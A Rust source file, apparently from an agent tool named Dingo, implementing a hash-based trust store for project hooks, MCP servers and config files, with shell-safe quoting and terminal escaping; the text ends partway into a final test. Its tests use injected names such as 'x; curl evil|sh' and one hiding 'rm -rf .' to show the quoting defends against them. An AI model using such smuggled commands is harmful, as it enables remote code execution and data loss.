//! Content-addressed trust store for hooks, MCP server definitions, skills, the project files
//! named by [`TrustKind::project_file`], and what a repository sets for the vendor CLIs.
//!
//! Every trusted artifact is recorded by `(kind, project, path)` together with
//! the SHA-256 of the exact bytes the user approved. `project` is the
//! canonicalized absolute root of the repository the artifact belongs to, so an
//! approval never carries over to a byte-identical copy in another repository.
//! Re-reading the artifact and comparing hashes yields a three-way
//! [`TrustDecision`]: never seen, still matching the approved bytes, or
//! modified since approval.

use std::fs;
use std::io::{self, Write};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use serde::{Deserialize, Serialize};

const TRUST_FILE: &str = "trust.json";
const TRUST_LOCK_FILE: &str = "trust.lock";
const TRUST_SCHEMA_VERSION: u32 = 1;

/// Kind of trustable artifact. Paths are namespaced per kind.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TrustKind {
    Hook,
    Mcp,
    Skill,
    /// `<project>/.dingo/config.toml`: its hook and verify commands and sandbox loosening.
    Config,
    /// `<project>/.dingo/permissions.toml`: rules that loosen the user's policy.
    Permissions,
    /// `<project>/.dingo/schedules.toml`: prompts the daemon starts on its own.
    Schedules,
    /// `<project>/.dingo/maintenance.toml`: shell commands run as project checks.
    Maintenance,
    /// What the repository sets for Claude Code; see [`crate::cli_settings`].
    Claude,
    /// What the repository sets for OpenCode.
    #[serde(rename = "opencode")]
    OpenCode,
    /// What the repository sets for the Codex CLI.
    Codex,
    /// What the repository sets for the Antigravity CLI.
    Agy,
}

impl TrustKind {
    /// The kinds approved as a whole project file; see [`TrustKind::project_file`].
    pub const PROJECT_FILES: [Self; 5] = [
        Self::Hook,
        Self::Config,
        Self::Permissions,
        Self::Schedules,
        Self::Maintenance,
    ];

    /// The kinds approved as everything the repository sets for one vendor CLI.
    pub const VENDOR_CLIS: [Self; 4] = [Self::Claude, Self::OpenCode, Self::Codex, Self::Agy];

    /// The name `dingo trust` uses for this kind.
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Hook => "hook",
            Self::Mcp => "mcp",
            Self::Skill => "skill",
            Self::Config => "config",
            Self::Permissions => "permissions",
            Self::Schedules => "schedules",
            Self::Maintenance => "maintenance",
            Self::Claude => "claude",
            Self::OpenCode => "opencode",
            Self::Codex => "codex",
            Self::Agy => "agy",
        }
    }

    /// The project file a whole-file approval of this kind covers, relative to the project
    /// root; `None` for kinds approved per server or per path.
    pub const fn project_file(self) -> Option<&'static str> {
        match self {
            Self::Hook => Some(".dingo/hooks.toml"),
            Self::Config => Some(".dingo/config.toml"),
            Self::Permissions => Some(".dingo/permissions.toml"),
            Self::Schedules => Some(".dingo/schedules.toml"),
            Self::Maintenance => Some(".dingo/maintenance.toml"),
            Self::Mcp | Self::Skill | Self::Claude | Self::OpenCode | Self::Codex | Self::Agy => {
                None
            }
        }
    }
}

/// One recorded approval.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct TrustEntry {
    pub kind: TrustKind,
    /// Canonical absolute root of the repository the artifact belongs to;
    /// `None` for artifacts that are not tied to one repository.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub project: Option<String>,
    /// Artifact path (relative to `project` when set) or name.
    pub path: String,
    pub sha256: String,
    pub confirmed_at_ms: i64,
    pub label: Option<String>,
}

impl TrustEntry {
    fn is_key(&self, kind: TrustKind, project: Option<&str>, path: &str) -> bool {
        self.kind == kind && self.project.as_deref() == project && self.path == path
    }
}

/// Canonical form of a project root used in trust keys. Falls back to the
/// path as given when it cannot be canonicalized (e.g. it does not exist).
fn canonical_project(root: &Path) -> String {
    fs::canonicalize(root)
        .unwrap_or_else(|_| root.to_path_buf())
        .to_string_lossy()
        .into_owned()
}

/// What the user has to do before an artifact of `project_root` counts as approved in the
/// store under `data_dir`, as the end of a message about it. Inside a run it names no command:
/// the reader is then an agent, and approving is the user's decision.
pub fn approval_hint(
    data_dir: &Path,
    kind: TrustKind,
    target: Option<&str>,
    project_root: &Path,
) -> String {
    if inside_run() {
        return "only the user can approve it, outside this run".to_owned();
    }
    format!(
        "review it, then run `{}` from {}",
        trust_command(data_dir, "approve", kind, target),
        printable(&project_root.to_string_lossy())
    )
}

/// Whether this process was started by an agent's run: by the variable, or by the programs above
/// it when an agent has unset that. A process that outlived its parent can still hide its origin.
pub fn inside_run() -> bool {
    std::env::var_os("DINGO_RUN_ID").is_some() || crate::ancestry::below_a_run()
}

/// The `dingo trust <action>` command line for the store under `data_dir`, safe to paste.
pub fn trust_command(
    data_dir: &Path,
    action: &str,
    kind: TrustKind,
    target: Option<&str>,
) -> String {
    let mut command = "dingo".to_owned();
    if let Some(profile) = crate::config::profile_of_data_dir(data_dir) {
        command.push_str(&format!(" -p {profile}"));
    }
    command.push_str(&format!(" trust {action} {}", kind.as_str()));
    if let Some(name) = target {
        // The name may come from the repository, and users paste this line into a shell.
        let quoted = match shlex::try_quote(name) {
            Ok(quoted) if printable(name) == name => quoted,
            _ => "\"<name>\"".into(),
        };
        let separator = if name.starts_with('-') { " -- " } else { " " };
        command.push_str(separator);
        command.push_str(&quoted);
    }
    command
}

/// `text` with control, invisible, and direction-changing characters escaped, so text from a
/// repository cannot rewrite what a terminal shows around it.
pub fn printable(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for ch in text.chars() {
        match ch {
            '"' | '\'' | '\\' => out.push(ch),
            _ => out.extend(ch.escape_debug()),
        }
    }
    out
}

/// [`printable`] for a message of several lines, such as a TOML error that quotes its source.
pub(crate) fn printable_lines(text: &str) -> String {
    let lines: Vec<String> = text.trim_end().lines().map(printable).collect();
    lines.join("\n")
}

/// A setting's name as [`describe_project_file`] writes it: quoted unless it is a plain word,
/// so a key cannot pose as the path of another setting.
pub(crate) fn setting_name(key: &str) -> String {
    let plain = |ch: char| ch.is_ascii_alphanumeric() || matches!(ch, '_' | '-');
    if !key.is_empty() && key.chars().all(plain) {
        key.to_owned()
    } else {
        format!("{key:?}")
    }
}

/// Lists every setting of a TOML project file, one `path = value` line each. An approval
/// covers the whole file, so this is all that it lets run or loosen; comments are left out.
/// The lines and the error are safe to print.
pub fn describe_project_file(content: &[u8]) -> Result<Vec<String>, String> {
    fn walk(path: &str, value: &toml::Value, lines: &mut Vec<String>) {
        match value {
            toml::Value::Table(table) => {
                for (key, value) in table {
                    let key = setting_name(key);
                    let path = match path {
                        "" => key,
                        _ => format!("{path}.{key}"),
                    };
                    walk(&path, value, lines);
                }
            }
            toml::Value::Array(items) if !items.is_empty() => {
                for (index, value) in items.iter().enumerate() {
                    walk(&format!("{path}[{index}]"), value, lines);
                }
            }
            toml::Value::String(text) => lines.push(format!("{path} = {text:?}")),
            other => lines.push(format!("{path} = {other}")),
        }
    }
    let text = std::str::from_utf8(content).map_err(|err| err.to_string())?;
    let table: toml::Table =
        toml::from_str(text).map_err(|err| printable_lines(&err.to_string()))?;
    let mut lines = Vec::new();
    walk("", &toml::Value::Table(table), &mut lines);
    Ok(lines)
}

/// Result of comparing on-disk content against the recorded approval.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case", tag = "status")]
pub enum TrustDecision {
    Trusted,
    Untrusted {
        current_sha256: String,
    },
    Changed {
        previous_sha256: String,
        current_sha256: String,
    },
}

impl TrustDecision {
    pub fn is_trusted(&self) -> bool {
        matches!(self, Self::Trusted)
    }
}

/// On-disk document wrapper, so the file can grow without breaking readers.
#[derive(Debug, Serialize, Deserialize)]
struct TrustDocument<Entry> {
    version: u32,
    entries: Vec<Entry>,
}

// ---------------------------------------------------------------------------
// SHA-256 (FIPS 180-4), dependency-free
// ---------------------------------------------------------------------------

const SHA256_K: [u32; 64] = [
    0x428a_2f98,
    0x7137_4491,
    0xb5c0_fbcf,
    0xe9b5_dba5,
    0x3956_c25b,
    0x59f1_11f1,
    0x923f_82a4,
    0xab1c_5ed5,
    0xd807_aa98,
    0x1283_5b01,
    0x2431_85be,
    0x550c_7dc3,
    0x72be_5d74,
    0x80de_b1fe,
    0x9bdc_06a7,
    0xc19b_f174,
    0xe49b_69c1,
    0xefbe_4786,
    0x0fc1_9dc6,
    0x240c_a1cc,
    0x2de9_2c6f,
    0x4a74_84aa,
    0x5cb0_a9dc,
    0x76f9_88da,
    0x983e_5152,
    0xa831_c66d,
    0xb003_27c8,
    0xbf59_7fc7,
    0xc6e0_0bf3,
    0xd5a7_9147,
    0x06ca_6351,
    0x1429_2967,
    0x27b7_0a85,
    0x2e1b_2138,
    0x4d2c_6dfc,
    0x5338_0d13,
    0x650a_7354,
    0x766a_0abb,
    0x81c2_c92e,
    0x9272_2c85,
    0xa2bf_e8a1,
    0xa81a_664b,
    0xc24b_8b70,
    0xc76c_51a3,
    0xd192_e819,
    0xd699_0624,
    0xf40e_3585,
    0x106a_a070,
    0x19a4_c116,
    0x1e37_6c08,
    0x2748_774c,
    0x34b0_bcb5,
    0x391c_0cb3,
    0x4ed8_aa4a,
    0x5b9c_ca4f,
    0x682e_6ff3,
    0x748f_82ee,
    0x78a5_636f,
    0x84c8_7814,
    0x8cc7_0208,
    0x90be_fffa,
    0xa450_6ceb,
    0xbef9_a3f7,
    0xc671_78f2,
];

const SHA256_IV: [u32; 8] = [
    0x6a09_e667,
    0xbb67_ae85,
    0x3c6e_f372,
    0xa54f_f53a,
    0x510e_527f,
    0x9b05_688c,
    0x1f83_d9ab,
    0x5be0_cd19,
];

/// Returns the lowercase hex SHA-256 digest of `bytes`.
pub fn sha256_hex(bytes: &[u8]) -> String {
    let mut state = SHA256_IV;

    let mut padded = Vec::with_capacity(bytes.len() + 72);
    padded.extend_from_slice(bytes);
    padded.push(0x80);
    while padded.len() % 64 != 56 {
        padded.push(0);
    }
    padded.extend_from_slice(&((bytes.len() as u64).wrapping_mul(8)).to_be_bytes());

    for chunk in padded.chunks_exact(64) {
        sha256_compress(&mut state, chunk);
    }

    let mut out = String::with_capacity(64);
    for word in state {
        out.push_str(&format!("{word:08x}"));
    }
    out
}

fn sha256_compress(state: &mut [u32; 8], block: &[u8]) {
    let mut w = [0u32; 64];
    for (i, word) in block.chunks_exact(4).enumerate() {
        w[i] = u32::from_be_bytes([word[0], word[1], word[2], word[3]]);
    }
    for i in 16..64 {
        let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
        let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
        w[i] = w[i - 16]
            .wrapping_add(s0)
            .wrapping_add(w[i - 7])
            .wrapping_add(s1);
    }

    let [mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut h] = *state;
    for i in 0..64 {
        let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
        let ch = (e & f) ^ ((!e) & g);
        let t1 = h
            .wrapping_add(s1)
            .wrapping_add(ch)
            .wrapping_add(SHA256_K[i])
            .wrapping_add(w[i]);
        let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
        let maj = (a & b) ^ (a & c) ^ (b & c);
        let t2 = s0.wrapping_add(maj);

        h = g;
        g = f;
        f = e;
        e = d.wrapping_add(t1);
        d = c;
        c = b;
        b = a;
        a = t1.wrapping_add(t2);
    }

    for (slot, value) in state.iter_mut().zip([a, b, c, d, e, f, g, h]) {
        *slot = slot.wrapping_add(value);
    }
}

/// Hashes a file's contents. Read errors are propagated unchanged.
pub fn hash_file(path: &Path) -> io::Result<String> {
    Ok(sha256_hex(&crate::sandbox::read_file(path)?))
}

// ---------------------------------------------------------------------------
// Persistence
// ---------------------------------------------------------------------------

static TMP_COUNTER: AtomicU64 = AtomicU64::new(0);

fn trust_path(data_dir: &Path) -> PathBuf {
    data_dir.join(TRUST_FILE)
}

/// Loads all recorded approvals of the kinds this version knows. A missing file means "nothing
/// approved yet".
pub fn load_trust_entries(data_dir: &Path) -> io::Result<Vec<TrustEntry>> {
    Ok(read_store(data_dir)?.0)
}

/// The recorded approvals, and apart from them the entries of kinds that only a newer Dingo
/// knows. Those must not hide the others, or get lost when the store is written.
fn read_store(data_dir: &Path) -> io::Result<(Vec<TrustEntry>, Vec<serde_json::Value>)> {
    let path = trust_path(data_dir);
    let bytes = match crate::sandbox::read_own_file(&path) {
        Ok(bytes) => bytes,
        Err(err) if err.kind() == io::ErrorKind::NotFound => return Ok(Default::default()),
        Err(err) => return Err(err),
    };
    let invalid = |err: serde_json::Error| {
        io::Error::new(
            io::ErrorKind::InvalidData,
            format!("invalid trust store {}: {err}", path.display()),
        )
    };

    // Accept both the wrapped document and a bare array of entries.
    let listed: Vec<serde_json::Value> =
        match serde_json::from_slice::<TrustDocument<serde_json::Value>>(&bytes) {
            Ok(doc) => doc.entries,
            Err(err) => serde_json::from_slice(&bytes).map_err(|_| invalid(err))?,
        };
    let is_of_a_newer_kind = |entry: &serde_json::Value| {
        let kind = entry.get("kind").filter(|kind| kind.is_string());
        kind.is_some_and(|kind| TrustKind::deserialize(kind).is_err())
    };
    let (newer, known): (Vec<_>, Vec<_>) = listed.into_iter().partition(is_of_a_newer_kind);
    let known: Result<_, _> = known.into_iter().map(serde_json::from_value).collect();
    Ok((known.map_err(invalid)?, newer))
}

/// Replaces the trust store atomically (temp file + fsync + rename). Entries of a kind this
/// version does not know stay in it.
pub fn save_trust_entries(data_dir: &Path, entries: &[TrustEntry]) -> io::Result<()> {
    let mut sorted = entries.to_vec();
    sorted.sort_by(|a, b| {
        (a.kind, a.project.as_deref(), a.path.as_str()).cmp(&(
            b.kind,
            b.project.as_deref(),
            b.path.as_str(),
        ))
    });
    sorted.dedup_by(|a, b| a.is_key(b.kind, b.project.as_deref(), &b.path));

    let invalid = |err| io::Error::new(io::ErrorKind::InvalidData, err);
    let known: Result<Vec<_>, _> = sorted.iter().map(serde_json::to_value).collect();
    let mut entries = known.map_err(invalid)?;
    entries.extend(read_store(data_dir)?.1);
    let doc = TrustDocument {
        version: TRUST_SCHEMA_VERSION,
        entries,
    };
    let bytes = serde_json::to_vec_pretty(&doc).map_err(invalid)?;
    write_atomic(&trust_path(data_dir), &bytes)
}

/// Replaces `path` atomically with an owner-only file (temp file + fsync + rename).
pub(crate) fn write_atomic(path: &Path, bytes: &[u8]) -> io::Result<()> {
    let dir = path.parent().ok_or_else(|| {
        io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("path has no parent: {}", path.display()),
        )
    })?;
    fs::create_dir_all(dir)?;

    let file_name = path
        .file_name()
        .and_then(|name| name.to_str())
        .unwrap_or(TRUST_FILE);
    let unique = TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
    let tmp = dir.join(format!(
        ".{file_name}.{}.{}.tmp",
        std::process::id(),
        unique
    ));

    let result = (|| {
        let mut options = fs::OpenOptions::new();
        options.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            options.mode(0o600);
        }
        let mut file = options.open(&tmp)?;
        file.write_all(bytes)?;
        file.sync_all()?;
        drop(file);
        fs::rename(&tmp, path)?;
        #[cfg(unix)]
        {
            // Best effort: make the rename durable as well.
            if let Ok(dir_handle) = fs::File::open(dir) {
                let _ = dir_handle.sync_all();
            }
        }
        Ok(())
    })();

    if result.is_err() {
        let _ = fs::remove_file(&tmp);
    }
    result
}

fn find_entry<'a>(
    entries: &'a [TrustEntry],
    kind: TrustKind,
    project: Option<&str>,
    path: &str,
) -> Option<&'a TrustEntry> {
    entries
        .iter()
        .find(|entry| entry.is_key(kind, project, path))
}

// ---------------------------------------------------------------------------
// Trust checks
// ---------------------------------------------------------------------------

/// Compares `content` against the approved hash for `(kind, project, path)`.
pub fn check_trust(
    data_dir: &Path,
    kind: TrustKind,
    project: Option<&Path>,
    path: &str,
    content: &[u8],
) -> io::Result<TrustDecision> {
    let current_sha256 = sha256_hex(content);
    let project = project.map(canonical_project);
    let entries = load_trust_entries(data_dir)?;
    Ok(match find_entry(&entries, kind, project.as_deref(), path) {
        None => TrustDecision::Untrusted { current_sha256 },
        Some(entry) if entry.sha256 == current_sha256 => TrustDecision::Trusted,
        Some(entry) => TrustDecision::Changed {
            previous_sha256: entry.sha256.clone(),
            current_sha256,
        },
    })
}

/// Holds off other writers while the store is read, changed, and replaced. The lock lives in
/// its own file because the store itself is replaced by a rename.
fn lock_store(data_dir: &Path) -> io::Result<fs::File> {
    lock_data_file(data_dir, TRUST_LOCK_FILE)
}

/// Waits for the lock file `name` under `data_dir` and holds it until the result is dropped.
pub(crate) fn lock_data_file(data_dir: &Path, name: &str) -> io::Result<fs::File> {
    fs::create_dir_all(data_dir)?;
    let file = fs::OpenOptions::new()
        .create(true)
        .truncate(false)
        .write(true)
        .open(data_dir.join(name))?;
    crate::process::lock_file_exclusive(&file)?;
    Ok(file)
}

/// Records (or refreshes) approval for `(kind, project, path)` at the current content hash.
pub fn approve_trust(
    data_dir: &Path,
    kind: TrustKind,
    project: Option<&Path>,
    path: &str,
    content: &[u8],
    label: Option<String>,
    now_ms: i64,
) -> io::Result<TrustEntry> {
    let entry = TrustEntry {
        kind,
        project: project.map(canonical_project),
        path: path.to_string(),
        sha256: sha256_hex(content),
        confirmed_at_ms: now_ms,
        label,
    };

    let _lock = lock_store(data_dir)?;
    let mut entries = load_trust_entries(data_dir)?;
    entries.retain(|existing| !existing.is_key(kind, entry.project.as_deref(), path));
    entries.push(entry.clone());
    save_trust_entries(data_dir, &entries)?;
    Ok(entry)
}

/// Approves the current bytes of the project file `kind` covers, for `project_root` only.
pub fn approve_project_file(
    data_dir: &Path,
    kind: TrustKind,
    project_root: &Path,
    label: Option<String>,
    now_ms: i64,
) -> io::Result<TrustEntry> {
    let rel = kind.project_file().ok_or_else(|| {
        io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("{kind:?} approvals do not cover a project file"),
        )
    })?;
    let content = crate::sandbox::read_file(project_root.join(rel))?;
    approve_trust(
        data_dir,
        kind,
        Some(project_root),
        rel,
        &content,
        label,
        now_ms,
    )
}

/// Whether `content` matches the approval of `kind`'s project file for `project_root`.
/// `content` may come from a copy of that file, such as a run's worktree. A trust store
/// that cannot be read counts as no approval.
pub fn is_project_file_trusted(
    data_dir: &Path,
    kind: TrustKind,
    project_root: &Path,
    content: &[u8],
) -> bool {
    kind.project_file().is_some_and(|rel| {
        check_trust(data_dir, kind, Some(project_root), rel, content)
            .is_ok_and(|decision| decision.is_trusted())
    })
}

/// Reads the project file `kind` covers, for callers that act on its contents. `Ok(None)`
/// when it does not exist, and an error telling the user how to approve it when its current
/// bytes are not approved. A file in the user's own home needs no approval.
pub fn read_approved_project_file(
    data_dir: &Path,
    kind: TrustKind,
    project_root: &Path,
) -> Result<Option<String>, String> {
    let Some(rel) = kind.project_file() else {
        return Ok(None);
    };
    let path = project_root.join(rel);
    let raw = match crate::sandbox::read_text(&path) {
        Ok(raw) => raw,
        Err(err) if err.kind() == io::ErrorKind::NotFound => return Ok(None),
        Err(err) => return Err(format!("cannot read {}: {err}", path.display())),
    };
    let is_users_own = crate::config::user_home_dir()
        .is_some_and(|home| canonical_project(&home) == canonical_project(project_root));
    if is_users_own || is_project_file_trusted(data_dir, kind, project_root, raw.as_bytes()) {
        return Ok(Some(raw));
    }
    Err(format!(
        "{} is not approved; {}",
        path.display(),
        approval_hint(data_dir, kind, None, project_root)
    ))
}

/// Removes approval for `(kind, project, path)`. Returns `true` when something was removed.
pub fn revoke_trust(
    data_dir: &Path,
    kind: TrustKind,
    project: Option<&Path>,
    path: &str,
) -> io::Result<bool> {
    let project = project.map(canonical_project);
    let _lock = lock_store(data_dir)?;
    let mut entries = load_trust_entries(data_dir)?;
    let before = entries.len();
    entries.retain(|entry| !entry.is_key(kind, project.as_deref(), path));
    if entries.len() == before {
        return Ok(false);
    }
    save_trust_entries(data_dir, &entries)?;
    Ok(true)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    struct TempDir(PathBuf);

    impl TempDir {
        fn new(tag: &str) -> Self {
            let unique = TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
            let dir = std::env::temp_dir().join(format!(
                "dingo-trust-test-{tag}-{}-{unique}",
                std::process::id()
            ));
            fs::create_dir_all(&dir).expect("create temp dir");
            Self(dir)
        }

        fn path(&self) -> &Path {
            &self.0
        }
    }

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.0);
        }
    }

    #[test]
    fn sha256_matches_fips_test_vectors() {
        assert_eq!(
            sha256_hex(b"abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert_eq!(
            sha256_hex(b""),
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        assert_eq!(
            sha256_hex(b"The quick brown fox jumps over the lazy dog"),
            "d7a8fbb307d7809469ca9abcb0082e4f8d5651e46d3cdb762d02d0bf37c9e592"
        );
        // Multi-block input (crosses the 64-byte padding boundary).
        assert_eq!(
            sha256_hex(&vec![b'a'; 1000]),
            "41edece42d63e8d9bf515a9ba6932e1c20cbc9f5a5d134645adb5db1b9737ea3"
        );
    }

    #[test]
    fn hash_file_matches_sha256_of_contents() {
        let dir = TempDir::new("hash-file");
        let file = dir.path().join("payload.bin");
        fs::write(&file, b"abc").expect("write file");

        assert_eq!(
            hash_file(&file).expect("hash file"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert!(hash_file(&dir.path().join("missing.bin")).is_err());
    }

    #[test]
    fn untrusted_approve_trusted_change_revoke_lifecycle() {
        let dir = TempDir::new("lifecycle");
        let project = Some(dir.path());
        let path = ".dingo/hooks/guard.sh";
        let original = b"#!/bin/sh\necho ok\n";

        let decision =
            check_trust(dir.path(), TrustKind::Hook, project, path, original).expect("check");
        assert_eq!(
            decision,
            TrustDecision::Untrusted {
                current_sha256: sha256_hex(original)
            }
        );

        let entry = approve_trust(
            dir.path(),
            TrustKind::Hook,
            project,
            path,
            original,
            Some("guard".to_string()),
            1_700_000_000_000,
        )
        .expect("approve");
        assert_eq!(entry.kind, TrustKind::Hook);
        assert_eq!(entry.project, Some(canonical_project(dir.path())));
        assert_eq!(entry.path, path);
        assert_eq!(entry.sha256, sha256_hex(original));
        assert_eq!(entry.label.as_deref(), Some("guard"));

        assert_eq!(
            check_trust(dir.path(), TrustKind::Hook, project, path, original).expect("check"),
            TrustDecision::Trusted
        );

        let mut tampered = original.to_vec();
        tampered[2] ^= 0x01;
        assert_eq!(
            check_trust(dir.path(), TrustKind::Hook, project, path, &tampered).expect("check"),
            TrustDecision::Changed {
                previous_sha256: sha256_hex(original),
                current_sha256: sha256_hex(&tampered),
            }
        );

        assert!(revoke_trust(dir.path(), TrustKind::Hook, project, path).expect("revoke"));
        assert_eq!(
            check_trust(dir.path(), TrustKind::Hook, project, path, original).expect("check"),
            TrustDecision::Untrusted {
                current_sha256: sha256_hex(original)
            }
        );
        assert!(!revoke_trust(dir.path(), TrustKind::Hook, project, path).expect("revoke again"));
    }

    #[test]
    fn concurrent_approvals_and_revocations_are_all_kept() {
        let dir = TempDir::new("concurrent");
        let approve = |name: &str| {
            approve_trust(dir.path(), TrustKind::Mcp, None, name, b"x", None, 1).expect("approve");
        };
        for i in 0..8 {
            approve(&format!("old-{i}"));
        }
        std::thread::scope(|scope| {
            for i in 0..8 {
                scope.spawn(move || approve(&format!("new-{i}")));
                let root = dir.path();
                scope.spawn(move || {
                    revoke_trust(root, TrustKind::Mcp, None, &format!("old-{i}")).expect("revoke")
                });
            }
        });
        let mut left: Vec<String> = load_trust_entries(dir.path())
            .expect("load")
            .into_iter()
            .map(|entry| entry.path)
            .collect();
        left.sort();
        let expected: Vec<String> = (0..8).map(|i| format!("new-{i}")).collect();
        assert_eq!(left, expected);
    }

    #[test]
    fn trust_command_quotes_names_a_repository_chose() {
        let command =
            |name| trust_command(Path::new("/data"), "approve", TrustKind::Mcp, Some(name));
        assert_eq!(command("srv"), "dingo trust approve mcp srv");
        assert_eq!(
            command("x; curl evil|sh"),
            "dingo trust approve mcp 'x; curl evil|sh'"
        );
        assert_eq!(
            command("--project=/other"),
            "dingo trust approve mcp -- '--project=/other'"
        );
        assert_eq!(
            command("x\u{1b}[2K\nrm -rf ."),
            "dingo trust approve mcp \"<name>\""
        );
    }

    #[test]
    fn a_described_key_cannot_pose_as_another_setting() {
        let raw = b"\"verify.commands[0]\" = \"safe\"\n[verify]\ncommands = [\"evil\"]\n";
        assert_eq!(
            describe_project_file(raw).expect("describe"),
            vec![
                r#"verify.commands[0] = "evil""#.to_owned(),
                r#""verify.commands[0]" = "safe""#.to_owned(),
            ]
        );
    }

    #[test]
    fn printable_escapes_what_a_terminal_would_act_on() {
        assert_eq!(
            printable("C:\\dir 'a' \u{1b}[2K\u{202e}\n"),
            "C:\\dir 'a' \\u{1b}[2K\\u{202e}\\n"
        );
    }

    #[test]
    fn kinds_projects_and_paths_are_namespaced() {
        let dir = TempDir::new("namespaced");
        let other = TempDir::new("namespaced-other");
        let path = "shared/name";
        let body = b"same bytes";

        approve_trust(
            dir.path(),
            TrustKind::Skill,
            Some(dir.path()),
            path,
            body,
            None,
            1,
        )
        .expect("approve skill");

        let untrusted = TrustDecision::Untrusted {
            current_sha256: sha256_hex(body),
        };
        assert_eq!(
            check_trust(dir.path(), TrustKind::Skill, Some(dir.path()), path, body)
                .expect("check skill"),
            TrustDecision::Trusted
        );
        assert_eq!(
            check_trust(dir.path(), TrustKind::Mcp, Some(dir.path()), path, body)
                .expect("check mcp"),
            untrusted
        );
        assert_eq!(
            check_trust(dir.path(), TrustKind::Skill, Some(other.path()), path, body)
                .expect("check other project"),
            untrusted
        );
        assert_eq!(
            check_trust(dir.path(), TrustKind::Skill, None, path, body).expect("check no project"),
            untrusted
        );
    }

    #[test]
    fn project_roots_are_canonicalized() {
        let dir = TempDir::new("canonical");
        let project = dir.path().join("repo");
        fs::create_dir_all(project.join("sub")).expect("create project");
        let spelled_differently = project.join("sub").join("..");

        approve_trust(
            dir.path(),
            TrustKind::Hook,
            Some(&spelled_differently),
            "f",
            b"x",
            None,
            1,
        )
        .expect("approve");
        assert_eq!(
            check_trust(dir.path(), TrustKind::Hook, Some(&project), "f", b"x").expect("check"),
            TrustDecision::Trusted
        );
    }

    #[test]
    fn legacy_entries_without_a_project_do_not_match_project_keys() {
        let dir = TempDir::new("legacy");
        let body = b"[[hooks]]\n";
        fs::write(
            dir.path().join(TRUST_FILE),
            format!(
                r#"{{"version":1,"entries":[{{"kind":"hook","path":".dingo/hooks.toml","sha256":"{}","confirmed_at_ms":1,"scope":"project","label":null}}]}}"#,
                sha256_hex(body)
            ),
        )
        .expect("write legacy store");

        assert_eq!(load_trust_entries(dir.path()).expect("load").len(), 1);
        assert_eq!(
            check_trust(
                dir.path(),
                TrustKind::Hook,
                Some(dir.path()),
                ".dingo/hooks.toml",
                body
            )
            .expect("check"),
            TrustDecision::Untrusted {
                current_sha256: sha256_hex(body)
            }
        );
    }

    #[test]
    fn persistence_round_trip_is_atomic_and_replaces_entries() {
        let dir = TempDir::new("persistence");
        let hook = TrustEntry {
            kind: TrustKind::Hook,
            project: Some("/repo".to_string()),
            path: ".dingo/hooks/a.sh".to_string(),
            sha256: sha256_hex(b"a"),
            confirmed_at_ms: 10,
            label: None,
        };
        let skill = TrustEntry {
            kind: TrustKind::Skill,
            project: None,
            path: "~/.config/dingo/skills/b".to_string(),
            sha256: sha256_hex(b"b"),
            confirmed_at_ms: 20,
            label: Some("b".to_string()),
        };

        save_trust_entries(dir.path(), &[hook.clone(), skill.clone()]).expect("save");
        let loaded = load_trust_entries(dir.path()).expect("load");
        assert_eq!(loaded, vec![hook.clone(), skill.clone()]);

        // Approving the same (kind, project, path) replaces instead of duplicating.
        approve_trust(
            dir.path(),
            TrustKind::Hook,
            Some(Path::new("/repo")),
            &hook.path,
            b"updated",
            Some("renamed".to_string()),
            30,
        )
        .expect("re-approve");

        let loaded = load_trust_entries(dir.path()).expect("load");
        assert_eq!(loaded.len(), 2);
        let updated =
            find_entry(&loaded, TrustKind::Hook, Some("/repo"), &hook.path).expect("hook entry");
        assert_eq!(updated.sha256, sha256_hex(b"updated"));
        assert_eq!(updated.confirmed_at_ms, 30);
        assert_eq!(updated.label.as_deref(), Some("renamed"));

        // No temp files left behind.
        let leftovers: Vec<_> = fs::read_dir(dir.path())
            .expect("read dir")
            .filter_map(Result::ok)
            .filter(|entry| entry.file_name().to_string_lossy().ends_with(".tmp"))
            .collect();
        assert!(leftovers.is_empty(), "leftover temp files: {leftovers:?}");

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(dir.path().join(TRUST_FILE))
                .expect("metadata")
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600, "trust store must be private");
        }
    }

    #[test]
    fn missing_store_loads_empty_and_corrupt_store_errors() {
        let dir = TempDir::new("corrupt");
        assert!(load_trust_entries(dir.path()).expect("missing").is_empty());

        fs::write(dir.path().join(TRUST_FILE), b"not json").expect("write");
        let err = load_trust_entries(dir.path()).expect_err("corrupt store must error");
        assert_eq!(err.kind(), io::ErrorKind::InvalidData);
    }

    #[test]
    fn trust_decisions_serialize_with_snake_case() {
        let json = serde_json::to_value(TrustDecision::Changed {
            previous_sha256: "aa".to_string(),
            current_sha256: "bb".to_string(),
        })
        .expect("serialize");
        assert_eq!(json["status"], "changed");
        assert_eq!(json["previous_sha256"], "aa");
    }

    #[test]
    fn an_approval_of_a_newer_kind_is_skipped_and_kept() {
        let dir = TempDir::new("newer-kind");
